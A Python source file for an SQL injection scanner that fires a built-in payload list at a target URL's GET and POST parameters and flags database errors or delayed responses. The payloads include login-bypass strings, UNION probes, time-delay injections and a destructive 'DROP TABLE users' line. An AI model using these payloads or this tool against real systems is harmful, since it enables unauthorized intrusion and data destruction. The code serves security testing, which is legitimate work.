import requests
import urllib.parse
from typing import List, Dict
import time

class SQLInjectionScanner:
    """Detect SQL injection vulnerabilities"""
    
    # Common SQL injection payloads
    SQL_PAYLOADS = [
        "' OR '1'='1",
        "' OR '1'='1' --",
        "' OR '1'='1' /*",
        "admin' --",
        "admin' #",
        "admin'/*",
        "' or 1=1--",
        "' or 1=1#",
        "' or 1=1/*",
        "') or '1'='1--",
        "') or ('1'='1--",
        "1' ORDER BY 1--",
        "1' ORDER BY 2--",
        "1' ORDER BY 3--",
        "1' UNION SELECT NULL--",
        "1' UNION SELECT NULL,NULL--",
        "1' UNION SELECT NULL,NULL,NULL--",
        "' AND 1=0 UNION ALL SELECT 'admin', '81dc9bdb52d04dc20036dbd8313ed055",
        "1'; DROP TABLE users--",
        "1' AND SLEEP(5)--",
        "1' WAITFOR DELAY '0:0:5'--",
    ]
    
    # SQL error messages that indicate vulnerability
    SQL_ERRORS = [
        "SQL syntax",
        "mysql_fetch",
        "mysql_num_rows",
        "mysqli",
        "ORA-01756",
        "PostgreSQL",
        "SQLite",
        "ODBC",
        "Microsoft SQL Native Client",
        "Incorrect syntax",
        "Unclosed quotation",
        "syntax error",
        "PostgreSQL query failed",
        "Warning: pg_",
        "valid MySQL result",
        "MySqlClient",
        "com.mysql.jdbc",
        "org.postgresql",
        "Unexpected end of command",
        "SQLServer JDBC Driver",
    ]
    
    def __init__(self, target_url: str, timeout: int = 10):
        self.target_url = target_url
        self.timeout = timeout
        self.vulnerabilities = []
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
    
    def test_url_parameter(self, param_name: str, param_value: str = "1") -> List[Dict]:
        """Test a URL parameter for SQL injection"""
        print(f"\n[*] Testing parameter: {param_name}")
        vulnerabilities = []
        
        # Parse URL
        parsed = urllib.parse.urlparse(self.target_url)
        params = urllib.parse.parse_qs(parsed.query)
        
        for payload in self.SQL_PAYLOADS:
            try:
                # Build test URL
                test_params = params.copy()
                test_params[param_name] = [payload]
                
                test_query = urllib.parse.urlencode(test_params, doseq=True)
                test_url = urllib.parse.urlunparse((
                    parsed.scheme, parsed.netloc, parsed.path,
                    parsed.params, test_query, parsed.fragment
                ))
                
                # Send request
                response = self.session.get(test_url, timeout=self.timeout)
                
                # Check for SQL errors in response
                if self._check_sql_errors(response.text):
                    vuln = {
                        'type': 'SQL Injection',
                        'severity': 'HIGH',
                        'parameter': param_name,
                        'payload': payload,
                        'url': test_url,
                        'evidence': 'SQL error detected in response'
                    }
                    vulnerabilities.append(vuln)
                    print(f"[!] VULNERABLE: {param_name} with payload: {payload[:50]}")
                    break  # Stop testing this parameter once vulnerability found
                
                # Check for time-based injection
                if "SLEEP" in payload or "WAITFOR" in payload:
                    if response.elapsed.total_seconds() > 5:
                        vuln = {
                            'type': 'Time-based SQL Injection',
                            'severity': 'HIGH',
                            'parameter': param_name,
                            'payload': payload,
                            'url': test_url,
                            'evidence': f'Response delayed by {response.elapsed.total_seconds():.2f} seconds'
                        }
                        vulnerabilities.append(vuln)
                        print(f"[!] TIME-BASED SQLI: {param_name}")
                        break
                
                time.sleep(0.5)  # Polite delay between requests
                
            except requests.exceptions.RequestException as e:
                print(f"[!] Request error: {e}")
                continue
        
        return vulnerabilities
    
    def test_post_parameter(self, param_name: str, data: Dict) -> List[Dict]:
        """Test a POST parameter for SQL injection"""
        print(f"\n[*] Testing POST parameter: {param_name}")
        vulnerabilities = []
        
        for payload in self.SQL_PAYLOADS:
            try:
                # Build test data
                test_data = data.copy()
                test_data[param_name] = payload
                
                # Send request
                response = self.session.post(self.target_url, data=test_data, timeout=self.timeout)
                
                # Check for SQL errors
                if self._check_sql_errors(response.text):
                    vuln = {
                        'type': 'SQL Injection (POST)',
                        'severity': 'HIGH',
                        'parameter': param_name,
                        'payload': payload,
                        'method': 'POST',
                        'evidence': 'SQL error detected in response'
                    }
                    vulnerabilities.append(vuln)
                    print(f"[!] VULNERABLE: {param_name} (POST) with payload: {payload[:50]}")
                    break
                
                time.sleep(0.5)
                
            except requests.exceptions.RequestException as e:
                print(f"[!] Request error: {e}")
                continue
        
        return vulnerabilities
    
    def _check_sql_errors(self, response_text: str) -> bool:
        """Check if response contains SQL error messages"""
        for error in self.SQL_ERRORS:
            if error.lower() in response_text.lower():
                return True
        return False
    
    def scan(self, params: List[str] = None, post_data: Dict = None) -> Dict:
        """Run SQL injection scan"""
        print(f"\n{'='*60}")
        print("SQL INJECTION SCANNER")
        print(f"{'='*60}")
        print(f"Target: {self.target_url}")
        
        all_vulnerabilities = []
        
        # Test GET parameters
        if params:
            for param in params:
                vulns = self.test_url_parameter(param)
                all_vulnerabilities.extend(vulns)
        else:
            # Auto-detect parameters from URL
            parsed = urllib.parse.urlparse(self.target_url)
            url_params = urllib.parse.parse_qs(parsed.query)
            for param in url_params.keys():
                vulns = self.test_url_parameter(param)
                all_vulnerabilities.extend(vulns)
        
        # Test POST parameters
        if post_data:
            for param in post_data.keys():
                vulns = self.test_post_parameter(param, post_data)
                all_vulnerabilities.extend(vulns)
        
        # Summary
        print(f"\n{'='*60}")
        print(f"SQL Injection vulnerabilities found: {len(all_vulnerabilities)}")
        print(f"{'='*60}\n")
        
        return {
            'target': self.target_url,
            'vulnerabilities': all_vulnerabilities,
            'total_found': len(all_vulnerabilities)
        }
